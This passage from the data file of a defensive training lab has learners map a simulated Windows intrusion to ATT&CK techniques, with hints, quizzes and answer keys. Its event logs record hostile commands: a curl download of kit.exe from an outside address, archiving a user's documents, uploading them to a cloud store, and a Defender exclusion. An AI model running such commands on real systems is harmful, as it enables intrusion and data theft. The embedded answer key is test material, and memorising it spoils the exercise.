	New value: Exclusions\\Paths\\C:\\Users\\Public`},{id:4688,at:"2026-11-18T01:24:40",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\curl.exe",ParentProcessName:"C:\\Windows\\System32\\cmd.exe",CommandLine:"curl.exe -o C:\\Users\\Public\\kit.exe http://203.0.113.50/kit"}},{id:4698,at:"2026-11-18T01:26:10",data:{SubjectUserName:"mary",TaskName:"\\Tide Update Check",TaskContent:"C:\\Users\\Public\\kit.exe --quiet"}},{id:4720,at:"2026-11-18T01:27:33",data:{SubjectUserName:"mary",SubjectDomainName:"WS-12",TargetUserName:"svc_print"}},{id:4732,at:"2026-11-18T01:27:35",data:{SubjectUserName:"mary",SubjectDomainName:"WS-12",MemberName:"WS-12\\svc_print",TargetUserName:"Administrators"}},{id:4688,at:"2026-11-18T01:40:12",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\tar.exe",ParentProcessName:"C:\\Windows\\System32\\cmd.exe",CommandLine:"tar.exe -a -c -f C:\\Users\\Public\\m.zip C:\\Users\\mary\\Documents"}},{id:4688,at:"2026-11-18T01:43:50",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\curl.exe",ParentProcessName:"C:\\Windows\\System32\\cmd.exe",CommandLine:"curl.exe -T C:\\Users\\Public\\m.zip https://box.cloudstore.example/u/8841/"}},{id:4688,at:"2026-11-18T01:46:02",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\cmd.exe",ParentProcessName:"C:\\Windows\\System32\\cmd.exe",CommandLine:"cmd.exe /c del C:\\Users\\Public\\m.zip"}}],frames:{resume:{in:{map:["guess","door"]},look:{map:["who","users"]},def:{map:["def","tool"]},stay:{map:["task","acc","grp"]},out:{map:["pack","out","del"]}},map:{title:"Mapped",lead:"Every line is one trace. Write the number of the technique behind it, as exact as the evidence allows. Look up what you do not know in the Technique Library.",file:"C:\\Users\\mary\\Documents\\mapping.csv",layer:{path:"C:\\Users\\mary\\Documents\\night-ws12.json",name:"Night on WS-12"},rows:[{id:"guess",time:"01:12",what:"Failed sign-ins for mary, one after the other, always another password",src:"Security, event 4625, logon type 3",want:"T1110.001",yes:"One account, many passwords.",no:{"T1110.003":"Spraying is one password for many accounts. Here it is always the account mary.","T1110.004":"Stuffing uses pairs from a leak, one try for each user. Here one user gets many tries."}},{id:"door",time:"01:21",what:"A sign-in from the internet through Remote Desktop succeeds. The laptop could be reached from outside",src:"Security, event 4624, logon type 10",want:"T1133",yes:"A service for remote access was the way in.",no:{"T1021.001":"This is Remote Desktop from one computer inside to the next one (Lateral Movement). He comes from outside. Look under Initial Access.",T1078:"He does use a real account, and you can note that as well. But the line is about the door: which kind of service was open to the internet?","T1078.003":"Right as an addition: mary is a local account. But the line is about the door: which kind of service was open to the internet?"}},{id:"who",time:"01:22",what:"whoami /all",src:"Security, event 4688",want:"T1033",yes:"He asks who he is and which rights he has.",no:{"T1059.003":"Yes, he types into the command prompt. But what does he want to know?"}},{id:"users",time:"01:22",what:"net user",src:"Security, event 4688",want:"T1087.001",yes:"He lists the accounts of this computer.",no:{"T1087.002":"That would be the accounts of a domain, with net user /domain. Here he asks this computer.","T1136.001":"net user with a name and /add makes an account. Without anything it only lists them."}},{id:"def",time:"01:23",what:"A new exception for C:\\Users\\Public in the settings of Defender",src:"Windows Defender/Operational, event 5007",want:"T1685",yes:"The protection still runs, but it does not look where he works.",no:{"T1564.012":"Close: this one is for using exceptions that exist already. He has made a new one, so he changed the tool."}},{id:"tool",time:"01:24",what:"curl.exe loads kit.exe from 203.0.113.50",src:"Security, event 4688",want:"T1105",yes:"He brings his own tool.",no:{"T1071.001":"The way is HTTP, that is true. But this line is not about orders. It is about a file that arrives."}},{id:"task",time:"01:26",what:"A new scheduled task, Tide Update Check, starts kit.exe every morning",src:"Security, event 4698",want:"T1053.005",yes:"Windows itself starts his program from now on."},{id:"acc",time:"01:27",what:"A new local account, svc_print",src:"Security, event 4720",want:"T1136.001",yes:"A way back that does not need the password of Mary."},{id:"grp",time:"01:27",what:"svc_print becomes a member of Administrators",src:"Security, event 4732",want:"T1098.007",yes:"Not a new account any more, but more rights for one that exists.",no:{"T1136.001":"The account was made in the line above. Now he changes something about it. Look at Account Manipulation."}},{id:"pack",time:"01:40",what:"tar.exe packs the documents of Mary into m.zip",src:"Security, event 4688",want:"T1560.001",yes:"A normal program of Windows does the work.",no:{T1005:"He reads local files, that is true. But the line shows how he packs them."}},{id:"out",time:"01:43",what:"curl.exe sends m.zip to box.cloudstore.example, a public storage service",src:"Security, event 4688",want:"T1567.002",yes:"The traffic goes to a normal service, and looks harmless.",no:{T1041:"That would be the same way on which his orders come. Here he uses a storage service in the cloud.",T1048:"Close: another way out. But there is a family of its own for web services."}},{id:"del",time:"01:46",what:"cmd.exe deletes m.zip",src:"Security, event 4688",want:"T1070.004",yes:"He cleans up. The log remembers it all the same.",no:{T1485:"Data Destruction wants to do damage. He deletes only his own file, to hide it."}}]}},risk:{dossier:{title:"How sure are we?",judge:"What do you write?",empty:"Choose a note.",items:[{id:"thin",name:"Note 1: a mail",sub:"From the notes of Owen",tabs:[{t:"Note",body:'"On Monday I got a phishing mail. I have deleted it at once. I do not remember whether there was a link or an attachment."'}],ask:[{id:"d",label:"Which number do you write?",options:["T1566, Phishing","T1566.001, Spearphishing Attachment","T1566.002, Spearphishing Link","None, because it was deleted"],want:["T1566, Phishing"],yes:"The parent is honest: it was phishing, and the kind is unknown.",no:"What do you know for sure, and what would you invent?"}]},{id:"guess",name:"Note 2: a feeling",sub:"From the notes of Tyler",tabs:[{t:"Note",body:`"He was in with admin rights for half an hour. **Surely** he has also read the passwords out of the memory. They all do that."

In the log there is no strange program that opened LSASS, no dump, no tool for it.`}],ask:[{id:"d",label:"What do you do with it?",options:["Write T1003.001 into the table, to be on the safe side","Leave it out of the table, and note that you looked and found no trace","Say nothing about it"],want:["Leave it out of the table, and note that you looked and found no trace"],yes:"A mapping contains what was seen. What you looked for and did not find is valuable too, but it has its own place in the report.",no:"The table says: this happened. Did it?"}]},{id:"two",name:"Note 3: one event, two numbers",sub:"From Martin",tabs:[{t:"Note",body:'"He signs in through Remote Desktop from the internet, **with the real password of Mary**. You wrote T1133. I would write T1078.003, Local Accounts. Who is right?"'}],ask:[{id:"d",label:"What do you answer?",options:["Only one number is allowed for each event","Both. One event can show two techniques: the door and the key","Neither, because the password was guessed"],want:["Both. One event can show two techniques: the door and the key"],yes:"T1133 is the service that was open, T1078.003 is the account that he used. Good tables have both.",no:"Think of a burglar with a copied key: he uses the back door, and he uses a key."}]}]}}},checks:[{id:"from",title:"Who knocked in the night? Find the address behind the failed sign-ins between 01:00 and 02:00",detail:"**Event Viewer**, Windows Logs, Security, event 4625. Or PowerShell",type:"answer_submitted",prompt:"IP address",accept:["198.51.100.77"],see:{t:"Reading the night",id:"s-reading-the-night"},near:[{k:"ans",v:"WIN-7F3K",html:"This is the name of his computer. We look for the address."},{k:"ans",v:"203.0.113.50",html:"From there he loaded a tool later. Look at event 4625."},{k:"prog",name:"Get-WinEvent"}],hints:["Open the Event Viewer, <code>Windows Logs</code>, <code>Security</code>. Filter for the event ID 4625.","Click on one of these events and look for <code>Source Network Address</code>.","They come from <strong>198.51.100.77</strong>. In PowerShell: <code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625} -MaxEvents 1 | Format-List Message</code>"],learnHtml:"Martin knows that the laptop was open to the internet for one night. Begin where every sign-in leaves a trace: in the Security log. A failed sign-in is event 4625, and it contains the address of the other side.",answer:{v:"198.51.100.77"},titleHtml:"Who knocked in the night? Find the address behind the failed sign-ins between 01:00 and 02:00",detailHtml:"<strong>Event Viewer</strong>, Windows Logs, Security, event 4625. Or PowerShell"},{id:"tries",title:"How many times did he try?",type:"answer_submitted",prompt:"Number",accept:["41"],see:{t:"Reading the night",id:"s-reading-the-night"},near:[{k:"prog",name:"Get-WinEvent"}],hints:["The Event Viewer shows the number of events above the list, after you have set the filter.","<code>(Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625}).Count</code>","There are <strong>41</strong>, every twelve seconds one."],learnHtml:"Somebody who has forgotten his password tries three or four times. How often did this visitor try? The number belongs into the report, because it shows that a person did not do this by hand.",answer:{v:"41"},titleHtml:"How many times did he try?"},{id:"in",title:"Map the first two lines of the **Mapping Table**: the failed sign-ins, and the open door",type:"simulated_state",condition:"map.guess == ok && map.door == ok",see:{t:"Twins",id:"s-twins"},near:[{k:"if",cond:"map.door == no || map.door == tactic",html:"Remote Desktop has two numbers. This one comes from the internet, so it is the way in: External Remote Services."},{k:"if",cond:"map.guess == ok",html:"The first line is right. Now the door: which service was open to the internet?"},{k:"if",cond:"map.guess == parent",html:"Right family. One user, many passwords: which sister?"}],hints:["Always the same account, and always another password. You had this in the lab before.","The door: in the library, look at the page of the tactic Initial Access. Which technique speaks about remote services?","<code>T1110.001</code> for the failed sign-ins, <code>T1133</code> for the open door."],learnHtml:"Now the first two lines of the table. Ask for the goal: with the first one he wants a password, with the second one he wants to come in. Write the number into the field on the right and press Enter. The table tells you when you are close.",answer:{steps:["<code>T1110.001</code> for the failed sign-ins, <code>T1133</code> for the open door."]},titleHtml:"Map the first two lines of the <strong>Mapping Table</strong>: the failed sign-ins, and the open door"},{id:"look",title:"What are the first two commands good for? Map `whoami` and `net user`",type:"simulated_state",condition:"map.who == ok && map.users == ok",see:{t:"Six steps",id:"s-six-steps"},near:[{k:"if",cond:"map.who == ok",html:"whoami is right. Now net user: he lists the accounts of this computer."},{k:"if",cond:"map.users == ok",html:"net user is right. Now whoami: who is signed in?"},{k:"if",cond:"map.users == parent",html:"Right family. The accounts of this computer, or of a domain?"}],hints:["<code>whoami</code> asks: which user am I? <code>net user</code> asks: which accounts are there?","In the library, search for <code>owner</code> and for <code>local account</code>. The first word you know from the full name of the technique.","<code>T1033</code> System Owner/User Discovery, and <code>T1087.001</code> Account Discovery: Local Account."],learnHtml:"He is in, and does what everybody does in a strange room: he looks around. Both commands only ask, they change nothing. The tactic is Discovery. Now find the exact technique for each question.",answer:{steps:["<code>T1033</code> System Owner/User Discovery, and <code>T1087.001</code> Account Discovery: Local Account."]},titleHtml:"What are the first two commands good for? Map <code>whoami</code> and <code>net user</code>"},{id:"excl",title:"At 01:23 he changed a setting of Defender. Which folder does the antivirus not look into any more?",detail:"Applications and Services Logs, Microsoft, Windows, Windows Defender, Operational. Or `Get-MpPreference`",type:"answer_submitted",prompt:"Folder",accept:["C:\\Users\\Public","c:\\users\\public\\"],see:{t:"Reading the night",id:"s-reading-the-night"},near:[{k:"ans",v:"kit.exe",html:"This is the file that he puts there afterwards. Which folder is it?"},{k:"prog",name:"Get-MpPreference"}],hints:["Event Viewer: <code>Applications and Services Logs</code>, <code>Microsoft</code>, <code>Windows</code>, <code>Windows Defender</code>, <code>Operational</code>. Event 5007.","In PowerShell: <code>(Get-MpPreference).ExclusionPath</code>","It is <strong>C:\\Users\\Public</strong>. Every user may write there."],learnHtml:"At 01:23 there is no new program, but something changed. The antivirus writes its own log. An exception for a folder means: whatever lies there will not be checked. Which folder has he chosen?",answer:{v:"C:\\Users\\Public"},titleHtml:"At 01:23 he changed a setting of Defender. Which folder does the antivirus not look into any more?",detailHtml:"Applications and Services Logs, Microsoft, Windows, Windows Defender, Operational. Or <code>Get-MpPreference</code>"},{id:"def",title:"Map this change, and the tool that he loaded afterwards",type:"simulated_state",condition:"map.def == ok && map.tool == ok",see:{t:"Twins",id:"s-twins"},near:[{k:"if",cond:"map.def == old",html:"This number was replaced in April 2026. The table tells you the new one."},{k:"if",cond:"map.def == ok",html:"Right. Now curl: does something come in, or does something go out?"},{k:"if",cond:"map.tool == tactic",html:"Right goal, wrong way. A file arrives here. Search for <code>transfer</code>."}],hints:["For the change of Defender, search for <code>disable</code> in the library.","For curl: a tool comes from outside to this computer. Search for <code>ingress</code>.","<code>T1685</code> Disable or Modify Tools, and <code>T1105</code> Ingress Tool Transfer."],learnHtml:"The antivirus still runs, all lamps are green, and it does not look into the one folder in which he works. In old reports you find the number T1562.001 for this. Try it, and see what the table says.",answer:{steps:["<code>T1685</code> Disable or Modify Tools, and <code>T1105</code> Ingress Tool Transfer."]},titleHtml:"Map this change, and the tool that he loaded afterwards"},{id:"task",title:"Under which name does his scheduled task hide?",detail:"Event 4698",type:"answer_submitted",prompt:"Name of the task",accept:["tide update check","\\tide update check"],see:{t:"Reading the night",id:"s-reading-the-night"},near:[{k:"ans",v:"kit.exe",html:"This is the program. What is the name of the task that starts it?"},{k:"prog",name:"Get-ScheduledTask"}],hints:["Event Viewer, Security log, event ID 4698.","<code>Get-ScheduledTask | Where-Object { $_.Actions.Execute -like &#39;*Public*&#39; }</code>","It is called <strong>Tide Update Check</strong>."],learnHtml:"His program shall also run tomorrow. Windows has a planner for that, and most people never look into it. The name of the task is chosen so that nobody asks. You see it in event 4698.",answer:{v:"tide update check"},titleHtml:"Under which name does his scheduled task hide?",detailHtml:"Event 4698"},{id:"stay",title:"He wants to come back, and has built three ways. Map the task, the account and the group",type:"simulated_state",condition:"map.task == ok && map.acc == ok && map.grp == ok",see:{t:"Twins",id:"s-twins"},near:[{k:"if",cond:"map.grp == sister",html:"Right family, Account Manipulation. He puts the account into a local group. Which sister is that?"},{k:"if",cond:"map.task == ok && map.acc == ok",html:"Two are right. The group: he changes an account that exists already."},{k:"if",cond:"map.task == ok",html:"The task is right. Now the account and the group."}],hints:["The task has its number under Scheduled Task/Job.","Event 4720 creates an account. Event 4732 changes an account that exists. For the second one, search for <code>groups</code>.","<code>T1053.005</code>, <code>T1136.001</code> and <code>T1098.007</code>."],learnHtml:"Three traces within a minute and a half, and all three have the same goal: to come back. But they are three different ways, and each of them needs its own alarm. Take care with the last two, they are not the same.",answer:{steps:["<code>T1053.005</code>, <code>T1136.001</code> and <code>T1098.007</code>."]},titleHtml:"He wants to come back, and has built three ways. Map the task, the account and the group"},{id:"out",title:"Map the last three lines: packing, sending, deleting",type:"simulated_state",condition:"map.pack == ok && map.out == ok && map.del == ok",see:{t:"Twins",id:"s-twins"},near:[{k:"if",cond:"map.out == parent",html:"Right family. A code repository, a text page, or a storage service?"},{k:"if",cond:"map.out == no || map.out == tactic",html:"Where does curl send the file? To a public storage service. Search for <code>cloud storage</code>."},{k:"if",cond:"map.pack == ok && map.out == ok",html:"Now the last line. Why does he delete his own file?"}],hints:["Packing with a utility: tactic Collection. Sending to a storage service: tactic Exfiltration. Deleting his own file: tactic Stealth.","Search for <code>archive</code>, for <code>cloud storage</code> and for <code>file deletion</code>.","<code>T1560.001</code>, <code>T1567.002</code> and <code>T1070.004</code>."],learnHtml:"Twelve minutes of silence, then he does what he came for. Three lines: he packs, he sends, he cleans up. All three with programs that belong to Windows. That is why the antivirus had nothing to say.",answer:{steps:["<code>T1560.001</code>, <code>T1567.002</code> and <code>T1070.004</code>."]},titleHtml:"Map the last three lines: packing, sending, deleting"},{id:"sure",title:"Three notes from colleagues. Decide in **How sure are we?** what goes into the table",type:"simulated_state",condition:"case.solved == 3",see:{t:"Honest gaps",id:"s-honest-gaps"},near:[{k:"if",cond:"case.solved == 2",html:"Two are right. One is left."},{k:"if",cond:"case.guess != ok && opened.guess",html:"Note 2: the log shows no trace. The table says &quot;this happened&quot;."}],hints:["Open <code>How sure are we?</code> and read the three notes.","What was seen, and what is only likely? And can one event show two things?","Note 1: T1566, Phishing. Note 2: leave it out, and note that you looked. Note 3: both."],learnHtml:"Colleagues send you notes for your table. They mean well, but not everything in them is evidence. How you deal with them decides whether other people can trust your table.",answer:{steps:["Note 1: T1566, Phishing.","Note 2: leave it out, and note that you looked.","Note 3: both."]},titleHtml:"Three notes from colleagues. Decide in <strong>How sure are we?</strong> what goes into the table"},{id:"csv",title:"The table was saved while you worked. Show it in PowerShell with `Import-Csv`",detail:"C:\\Users\\mary\\Documents\\mapping.csv",type:"simulated_state",condition:"map.n == 12 && typed(/(import-csv|ipcsv).*mapping\\.csv/i)",see:{t:"After the mapping",id:"s-after-the-mapping"},near:[{k:"if",cond:"map.n < 12",html:"Not all lines of the Mapping Table are right yet."},{k:"prog",name:"Import-Csv"}],hints:["First all twelve lines must be right.","The file is <code>C:\\Users\\mary\\Documents\\mapping.csv</code>.","<code>Import-Csv C:\\Users\\mary\\Documents\\mapping.csv</code>"],learnHtml:"The table on the screen is for you. For others you need a file. The Mapping Table has written one after every line. Have a look at it in the way that a program would read it.",answer:{cmds:["[psadmin] Import-Csv C:\\Users\\mary\\Documents\\mapping.csv"]},titleHtml:"The table was saved while you worked. Show it in PowerShell with <code>Import-Csv</code>",detailHtml:"C:\\Users\\mary\\Documents\\mapping.csv"},{id:"layer",title:"Make a layer from it, so that others can put it on the map",type:"simulated_state",condition:"map.layer == 12",see:{t:"After the mapping",id:"s-after-the-mapping"},near:[{k:"if",cond:"map.layer >= 1",html:"The layer was made before the table was complete. Press the button once more."}],hints:["Look at the top of the Mapping Table.","Press the green button.","<code>Make a layer from it</code>. The file is called night-ws12.json."],learnHtml:"Last step: a layer. It contains the same numbers in a form that every ATT&amp;CK map can read, with your notes as comments. Northgate Foods can put it over their own map and see at once: would we have noticed this night?",answer:{steps:["<code>Make a layer from it</code>.","The file is called night-ws12.json."]},titleHtml:"Make a layer from it, so that others can put it on the map"}],flags:[],quiz:[{id:"q1",prompt:"What is the first question when you map an event?",options:["Which number is the closest one in the list?","Which group usually does this?","How dangerous is it, on a scale from one to ten?","What did the attacker do here, and what did he want to reach?"],correct:3,explanation:"First understand the behaviour, then the goal, and only then look for the number. Whoever begins with the number finds what he wanted to find.",promptHtml:"What is the first question when you map an event?",optionsHtml:["Which number is the closest one in the list?","Which group usually does this?","How dangerous is it, on a scale from one to ten?","What did the attacker do here, and what did he want to reach?"],explHtml:"First understand the behaviour, then the goal, and only then look for the number. Whoever begins with the number finds what he wanted to find."},{id:"q2",prompt:"You know that it was phishing, but not which kind. What do you write?",options:["The parent, T1566","The most frequent kind, T1566.001","Nothing, until you know it","All four sub-techniques, to be complete"],correct:0,explanation:"As exact as the evidence, not more exact. A guessed sub-technique looks precise and is wrong in half of the cases.",promptHtml:"You know that it was phishing, but not which kind. What do you write?",optionsHtml:["The parent, T1566","The most frequent kind, T1566.001","Nothing, until you know it","All four sub-techniques, to be complete"],explHtml:"As exact as the evidence, not more exact. A guessed sub-technique looks precise and is wrong in half of the cases."},{id:"q3",prompt:"A new account is made at 01:27:33 and put into the group Administrators at 01:27:35. How many techniques are that?",options:["None, because administrators do that every day","One, because only two seconds lie between them","Two: Create Account and Account Manipulation","One, because it was one command"],correct:2,explanation:"Two different actions with two different events, 4720 and 4732. You need two alarms to notice them.",promptHtml:"A new account is made at 01:27:33 and put into the group Administrators at 01:27:35. How many techniques are that?",optionsHtml:["None, because administrators do that every day","One, because only two seconds lie between them","Two: Create Account and Account Manipulation","One, because it was one command"],explHtml:"Two different actions with two different events, 4720 and 4732. You need two alarms to notice them."},{id:"q4",prompt:"Remote Desktop from the internet to a laptop, and Remote Desktop from this laptop to a server. Why are these two different techniques?",options:["The second one is always slower","The first one is allowed, the second one is not","They are not, both are T1021.001 because the program is the same","The first one is the way in, the second one is the way on"],correct:3,explanation:"The same program, but another goal. T1133 is under Initial Access, T1021.001 under Lateral Movement.",promptHtml:"Remote Desktop from the internet to a laptop, and Remote Desktop from this laptop to a server. Why are these two different techniques?",optionsHtml:["The second one is always slower","The first one is allowed, the second one is not","They are not, both are T1021.001 because the program is the same","The first one is the way in, the second one is the way on"],explHtml:"The same program, but another goal. T1133 is under Initial Access, T1021.001 under Lateral Movement."},{id:"q5",prompt:"You looked for traces of stolen passwords in memory and found none. What do you do with this?",options:["Forget it",'Write "searched, nothing found" next to the table',"Repeat the search until something appears, because everybody does it","Map T1003.001 all the same, because it is likely"],correct:1,explanation:"Others will ask exactly this. The table contains only what was seen, and the text says where you looked.",promptHtml:"You looked for traces of stolen passwords in memory and found none. What do you do with this?",optionsHtml:["Forget it","Write &quot;searched, nothing found&quot; next to the table","Repeat the search until something appears, because everybody does it","Map T1003.001 all the same, because it is likely"],explHtml:"Others will ask exactly this. The table contains only what was seen, and the text says where you looked."}],groups:[{title:"The door",checks:["from","tries","in"]},{title:"He looks around and gets ready",checks:["look","excl","def"]},{title:"He wants to come back",checks:["task","stay"]},{title:"The theft",checks:["out","sure"]},{title:"Pass it on",checks:["csv","layer"]}],walk:`<ol>
<li>Event Viewer, Security, filter 4625: the source address is 198.51.100.77.</li>
<li><code>(Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625}).Count</code>: 41.</li>
<li>T1110.001 for the failed sign-ins, T1133 for the open door.</li>
<li>T1033 for <code>whoami</code>, T1087.001 for <code>net user</code>.</li>
<li><code>(Get-MpPreference).ExclusionPath</code>: C:\\Users\\Public.</li>
<li>T1685 for the exception, T1105 for the tool.</li>
<li>Event 4698: Tide Update Check.</li>
<li>T1053.005, T1136.001, T1098.007.</li>
<li>T1560.001, T1567.002, T1070.004.</li>
<li>How sure are we?: T1566, leave it out and say that you searched, both.</li>
<li><code>Import-Csv C:\\Users\\mary\\Documents\\mapping.csv</code></li>
<li>Mapping Table: <code>Make a layer from it</code>.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Six steps from an event to an ATT&amp;CK number</li>
<li>How to choose between techniques that look alike</li>
<li>When to stop at the parent, and when to write nothing</li>
<li>What to do with the finished table</li>
</ul>
<h2 id="s-what-mapping-is-good-for">What mapping is good for</h2>
<p><strong>Mapping</strong> means: you take what happened and give it its ATT&amp;CK number. It is translation work. Out of a list of events that only you understand comes a list that every other team can read, search and compare.</p>
<p>With a mapping you can</p>
<ul>
<li>tell a partner exactly what to look for,</li>
<li>compare this attack with others,</li>
<li>see which of the steps you noticed, and which you did not.</li>
</ul>
<h2 id="s-six-steps">Six steps</h2>
<p>The American authority CISA has published a guide for mapping. Its way, a little shortened:</p>
<ol>
<li><strong>Find the behaviour.</strong> What did the attacker <em>do</em>? An address or a file name is no behaviour. &quot;He loaded a program from the internet&quot; is one.</li>
<li><strong>Understand it.</strong> Look up the command. What does <code>net user</code> do without anything behind it?</li>
<li><strong>Name the tactic.</strong> What did he want to reach at this moment?</li>
<li><strong>Find the technique.</strong> Look at the page of the tactic, or search for a word.</li>
<li><strong>Look for a sub-technique.</strong> Does the evidence say so much?</li>
<li><strong>Compare with somebody else.</strong> Let a colleague map the same events. Where you differ, you both learn something.</li>
</ol>
<p>Step 3 is the most important one. It keeps you from choosing a number only because a word fits.</p>
<h2 id="s-reading-the-night">Reading the night</h2>
<p>On this laptop, Windows writes down every start of a program (<strong>audit policy</strong>: Process Creation). You know the Event Viewer from Windows 101. These events matter tonight:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Event</th>
<th>Log</th>
<th>It means</th>
</tr>
</thead>
<tbody><tr>
<td>4625</td>
<td>Security</td>
<td>A sign-in failed</td>
</tr>
<tr>
<td>4624</td>
<td>Security</td>
<td>A sign-in succeeded. Logon type 10 is Remote Desktop</td>
</tr>
<tr>
<td>4688</td>
<td>Security</td>
<td>A program was started, with its command line</td>
</tr>
<tr>
<td>4698</td>
<td>Security</td>
<td>A scheduled task was created</td>
</tr>
<tr>
<td>4720</td>
<td>Security</td>
<td>An account was created</td>
</tr>
<tr>
<td>4732</td>
<td>Security</td>
<td>Somebody became a member of a local group</td>
</tr>
<tr>
<td>5007</td>
<td>Windows Defender, Operational</td>
<td>A setting of the antivirus was changed</td>
</tr>
</tbody></table></div>
<p>The failed tries tonight have logon type 3 (network), although he used Remote Desktop. That is normal: Windows checks the password before it opens the desktop. Only the successful sign-in gets type 10.</p>
<p>In PowerShell (Admin):</p>
<pre><code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4688} | Format-List TimeCreated, Message
Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; StartTime=&#39;2026-11-18 01:00&#39;; EndTime=&#39;2026-11-18 02:00&#39;} | Group-Object Id
(Get-MpPreference).ExclusionPath                 folders into which Defender does not look
Get-ScheduledTask | Where-Object { $_.Actions.Execute -like &#39;*Public*&#39; }
</code></pre>
<h2 id="s-twins">Twins</h2>
<p>Some techniques look alike. Ask for the goal, and they separate:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>You see</th>
<th>It can be</th>
<th>The difference</th>
</tr>
</thead>
<tbody><tr>
<td>Remote Desktop</td>
<td>T1133 External Remote Services</td>
<td>He comes from the internet: Initial Access</td>
</tr>
<tr>
<td></td>
<td>T1021.001 Remote Desktop Protocol</td>
<td>He goes on from a computer inside: Lateral Movement</td>
</tr>
<tr>
<td>An account</td>
<td>T1136.001 Local Account</td>
<td>A new one is made</td>
</tr>
<tr>
<td></td>
<td>T1098.007 Additional Local or Domain Groups</td>
<td>An existing one gets more rights</td>
</tr>
<tr>
<td>curl</td>
<td>T1105 Ingress Tool Transfer</td>
<td>A tool comes in</td>
</tr>
<tr>
<td></td>
<td>T1567.002 Exfiltration to Cloud Storage</td>
<td>Data goes out to a storage service</td>
</tr>
<tr>
<td></td>
<td>T1041 Exfiltration Over C2 Channel</td>
<td>Data goes out on the way of the orders</td>
</tr>
<tr>
<td>Many failed sign-ins</td>
<td>T1110.001, .003, .004</td>
<td>Who gets which password? See the lab before</td>
</tr>
<tr>
<td>A changed antivirus</td>
<td>T1685 Disable or Modify Tools</td>
<td>In reports before April 2026: T1562.001</td>
</tr>
</tbody></table></div>
<p>And one event can show <strong>two</strong> techniques. Whoever signs in from the internet with a real password uses an open service (T1133) <em>and</em> a valid account (T1078). Then you write both.</p>
<h2 id="s-honest-gaps">Honest gaps</h2>
<p>Three rules for thin evidence:</p>
<ul>
<li><strong>Only as exact as the evidence.</strong> You know that it was phishing, but not which kind? Then T1566, without a point. A parent that is right is better than a sub-technique that is guessed.</li>
<li><strong>Only what happened.</strong> &quot;They all do that&quot; is no evidence.</li>
<li><strong>Write down where you looked.</strong> &quot;We searched for traces of stolen passwords in memory and found none&quot; is a good sentence. It does not belong in the table, but next to it.</li>
</ul>
<h2 id="s-after-the-mapping">After the mapping</h2>
<p>Here the Mapping Table saves your work as a CSV file, and it can make a <strong>layer</strong>. A layer is a file with ATT&amp;CK numbers and marks, which you can put on the map. That is the next lab.</p>
<pre><code>Import-Csv C:\\Users\\mary\\Documents\\mapping.csv | Format-Table
</code></pre>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.cisa.gov/sites/default/files/2023-01/Best%20Practices%20for%20MITRE%20ATTCK%20Mapping.pdf" target="_blank" rel="noopener noreferrer">CISA: Best Practices for MITRE ATT&amp;CK Mapping (PDF)</a></li>
<li><a href="https://attack.mitre.org/techniques/T1133/" target="_blank" rel="noopener noreferrer">ATT&amp;CK T1133: External Remote Services</a></li>
<li><a href="https://attack.mitre.org/techniques/T1685/" target="_blank" rel="noopener noreferrer">ATT&amp;CK T1685: Disable or Modify Tools</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"05-coverage-map",title:"A map of what you can see",summary:"Northgate Foods wants to know which attacks you would notice. Colour the ATT&CK matrix with your own alarms, put the ways of the attackers over it, and let the map show you the holes. Then find an honest sentence for it.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["mitre att&ck","coverage","layers","navigator","gap analysis","jq"],objectives:["Build a layer with scores and comments","Combine two layers with a score expression","Find the gaps between threats and alarms","Bring an old layer up to date","Say honestly what a coloured field means"],standards:{mitre_attack:["T1566.001","T1059.001","T1110.003","T1053.005","T1021.001","T1486"],nist:["CSWP 29"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["chart","terminal","dossier","atlas","files","guide"],open:["chart"],banner:!1,notify:{title:"Which ones would you notice?",body:"Mary: Northgate Foods is waiting for our answer. The harbour association has made a map of the attacks on carriers, it is in the folder layers. Martin has written down our eight alarms. Can you put one over the other?",icon:"chart"},files:[{path:"/home/learner/alarms/README",age:1,content:`Our alarms, 17 November 2026, Martin

T1566.001  mail with a macro document
T1059.001  PowerShell with a hidden window or an encoded command
T1110.003  one address, many accounts, failed sign-ins
T1053.005  new scheduled task
T1136.001  new local account
T1021.001  Remote Desktop between our computers. ONLY ON THE SERVERS, not on the laptops
T1046      one computer asks many others for open ports
T1486      more than 200 files changed in a minute on the file server
`}],frames:{resume:{threat:{open:["~/layers/carriers.json"]},mine:{layer:{name:"ours"}},score:{layer:{name:"ours",techniques:[["T1021.001",1],["T1046",1],["T1053.005",1],["T1059.001",1],["T1110.003",1],["T1136.001",1],["T1486",1],["T1566.001",1]]}},range:{layer:{name:"ours",techniques:[["T1021.001",1],["T1046",1],["T1053.005",1],["T1059.001",1],["T1110.003",1],["T1136.001",1],["T1486",1],["T1566.001",1]],gradient:{colors:["#ff6666ff","#ffe766ff","#8ec843ff"],minValue:0,maxValue:1}}},limit:{layer:{name:"ours",techniques:[["T1021.001",1,"only on the servers"],["T1046",1],["T1053.005",1],["T1059.001",1],["T1110.003",1],["T1136.001",1],["T1486",1],["T1566.001",1]],gradient:{colors:["#ff6666ff","#ffe766ff","#8ec843ff"],minValue:0,maxValue:1}}},save:{save:!0},gaps:{layer:{name:"gaps",techniques:[["T1071.001",1],["T1078",1],["T1083",1],["T1087.001",1],["T1105",1],["T1133",1],["T1204.002",1],["T1490",1],["T1547.001",1],["T1560.001",1],["T1567.002",1],["T1685",1],["T1046",0],["T1136.001",0],["T1021.001",0],["T1053.005",0],["T1059.001",0],["T1110.003",0],["T1486",0],["T1566.001",0]]}},jq:{save:!0}},chart:{dir:"~/layers",files:[{path:"~/layers/carriers.json",name:"Attacks on carriers",description:"Harbour association, November 2026. 